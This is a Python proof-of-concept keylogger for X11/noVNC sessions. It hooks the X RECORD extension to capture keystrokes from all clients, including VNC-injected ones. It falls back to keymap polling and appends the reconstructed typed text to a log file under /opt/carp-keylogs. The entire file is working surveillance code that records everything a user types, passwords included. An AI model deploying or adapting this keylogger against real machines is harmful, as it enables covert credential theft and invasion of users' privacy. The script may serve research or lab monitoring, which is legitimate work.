#!/usr/bin/env python3
"""
Minimal X11 keylogger for noVNC PoC.
Logs keys as the user entered them (no timestamps) to the given file (append).
Tries X RECORD extension first (captures VNC-injected keys); falls back to XQueryKeymap polling.
"""

import os
import signal
import sys
import time

from Xlib import X, XK, display

# Modifier-only keys we skip (don't log)
SKIP_KEYS = frozenset({
    "Shift_L", "Shift_R", "Control_L", "Control_R",
    "Alt_L", "Alt_R", "Super_L", "Super_R", "Meta_L", "Meta_R",
    "ISO_Level3_Shift", "Menu",
})

# Keysym name -> display name for special keys
DISPLAY_NAMES = {
    "Return": "Enter",
    "BackSpace": "Backspace",
    "Tab": "Tab",
    "Escape": "Escape",
    "space": " ",
}

# What to write to the log stream for each key (empty string = skip)
STREAM_WRITE = {
    "Enter": "\n",
    "Tab": "\t",
    " ": " ",
    "Backspace": "",  # skip (no undo in log)
    "Escape": "",
    "period": ".",
    "comma": ",",
    "minus": "-",
    "plus": "+",
    "slash": "/",
    "backslash": "\\",
    "equal": "=",
    "bracketleft": "[",
    "bracketright": "]",
    "semicolon": ";",
    "apostrophe": "'",
    "grave": "`",
    "numbersign": "#",
    "asterisk": "*",
    "parenleft": "(",
    "parenright": ")",
    "colon": ":",
    "exclam": "!",
    "at": "@",
    "dollar": "$",
    "percent": "%",
    "asciicircum": "^",
    "ampersand": "&",
    "underscore": "_",
    "quotedbl": '"',
    "less": "<",
    "greater": ">",
    "question": "?",
}

XKBD_SIZE = 32 * 8  # 256 bits
DELAY_S = 0.01
# Skip logging for the first N polls so initial keymap state doesn't produce a phantom key
WARMUP_ITERS = 3

# Reverse lookup: keysym int → name string (built once at import)
_KEYSYM_TO_NAME: dict[int, str] = {}
for _attr in dir(XK):
    if _attr.startswith("XK_"):
        _KEYSYM_TO_NAME[getattr(XK, _attr)] = _attr[3:]


def getbit(keymap, idx):
    """Keymap is list of 32 ints; idx 0..255."""
    if idx >= XKBD_SIZE:
        return 0
    return (keymap[idx // 8] >> (idx % 8)) & 1


def has_shift(keymap, modmap):
    """modmap[0] = list of keycodes for Shift."""
    for kc in modmap[0]:
        if kc and getbit(keymap, kc):
            return True
    return False


def keysym_to_name(display_obj, keysym):
    """Convert keysym to string name via pre-built reverse lookup."""
    if not keysym:
        return ""
    return _KEYSYM_TO_NAME.get(keysym, "")


def key_display_name(name):
    """Map keysym name to short display name; return '' for keys to skip."""
    if not name or name in SKIP_KEYS:
        return ""
    return DISPLAY_NAMES.get(name, name if len(name) == 1 else name)


def key_to_stream(disp):
    """What to append to the log for this key (exactly as user entered). Empty = skip."""
    if disp in STREAM_WRITE:
        return STREAM_WRITE[disp]
    if len(disp) == 1:
        return disp
    return ""


def write_key(logfile, dpy, keycode, shift_mask):
    """Resolve keycode+shift to character and append to logfile. Returns True if wrote."""
    column = 1 if shift_mask else 0
    keysym = dpy.keycode_to_keysym(keycode, column)
    if not keysym:
        return False
    name = keysym_to_name(dpy, keysym)
    disp = key_display_name(name)
    if not disp:
        return False
    to_write = key_to_stream(disp)
    if not to_write:
        return False
    try:
        logfile.write(to_write)
        logfile.flush()
    except OSError:
        pass
    return True


def run_record_keylogger(logfile, display_str):
    """Use X RECORD extension to capture key events (works when VNC injects keys)."""
    try:
        from Xlib.ext import record
        from Xlib.protocol import rq
    except ImportError:
        return False
    record_dpy = display.Display(display_str)
    local_dpy = display.Display(display_str)
    if not record_dpy.has_extension("RECORD"):
        record_dpy.close()
        local_dpy.close()
        return False

    ctx = record_dpy.record_create_context(
        0,
        [record.AllClients],
        [{
            "core_requests": (0, 0),
            "core_replies": (0, 0),
            "ext_requests": (0, 0, 0, 0),
            "ext_replies": (0, 0, 0, 0),
            "delivered_events": (0, 0),
            "device_events": (X.KeyPress, X.KeyRelease),
            "errors": (0, 0),
            "client_started": False,
            "client_died": False,
        }],
    )

    def signal_handler(signum, frame):
        try:
            record_dpy.record_disable_context(ctx)
            record_dpy.flush()
        except Exception:
            pass
    signal.signal(signal.SIGTERM, signal_handler)
    signal.signal(signal.SIGINT, signal_handler)

    def record_callback(reply):
        if reply.category != record.FromServer:
            return
        if reply.client_swapped or not len(reply.data) or reply.data[0] < 2:
            return
        data = reply.data
        while len(data):
            try:
                event, data = rq.EventField(None).parse_binary_value(
                    data, record_dpy.display, None, None
                )
            except Exception:
                break
            if event.type == X.KeyPress:
                shift_mask = bool(getattr(event, "state", 0) & (X.ShiftMask | X.LockMask))
                write_key(logfile, local_dpy, event.detail, shift_mask)

    try:
        record_dpy.record_enable_context(ctx, record_callback)
    except Exception:
        pass
    record_dpy.record_free_context(ctx)
    record_dpy.close()
    local_dpy.close()
    return True


def run_keymap_keylogger(logfile, display_str):
    """Fallback: XQueryKeymap polling (may not see VNC-injected keys)."""
    dpy = display.Display(display_str)
    modmap = dpy.get_modifier_mapping()
    prev = dpy.query_keymap()
    n_iter = 0
    running = [True]

    def signal_handler(signum, frame):
        running[0] = False
    signal.signal(signal.SIGTERM, signal_handler)
    signal.signal(signal.SIGINT, signal_handler)

    while running[0]:
        time.sleep(DELAY_S)
        curr = dpy.query_keymap()
        for i in range(XKBD_SIZE):
            if getbit(curr, i) and not getbit(prev, i):
                column = 1 if has_shift(curr, modmap) else 0
                keysym = dpy.keycode_to_keysym(i, column)
                if not keysym:
                    continue
                name = keysym_to_name(dpy, keysym)
                disp = key_display_name(name)
                if not disp:
                    continue
                to_write = key_to_stream(disp)
                if not to_write:
                    continue
                if n_iter < WARMUP_ITERS:
                    continue
                try:
                    logfile.write(to_write)
                    logfile.flush()
                except OSError:
                    pass
        prev = curr
        n_iter += 1
    dpy.close()


def main():
    logpath = os.environ.get("carp_KEYLOG_PATH", "/opt/carp-keylogs/keylog.txt")
    display_str = os.environ.get("DISPLAY", ":0")
    if len(sys.argv) >= 2:
        logpath = sys.argv[1]

    try:
        logfile = open(logpath, "a", encoding="utf-8")
    except OSError as e:
        print(f"carp-keylogger: cannot open {logpath}: {e}", file=sys.stderr)
        return 1

    try:
        logfile.write("\n[keylogger started]\n")
        logfile.flush()
    except OSError:
        pass

    if run_record_keylogger(logfile, display_str):
        pass
    else:
        run_keymap_keylogger(logfile, display_str)

    logfile.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
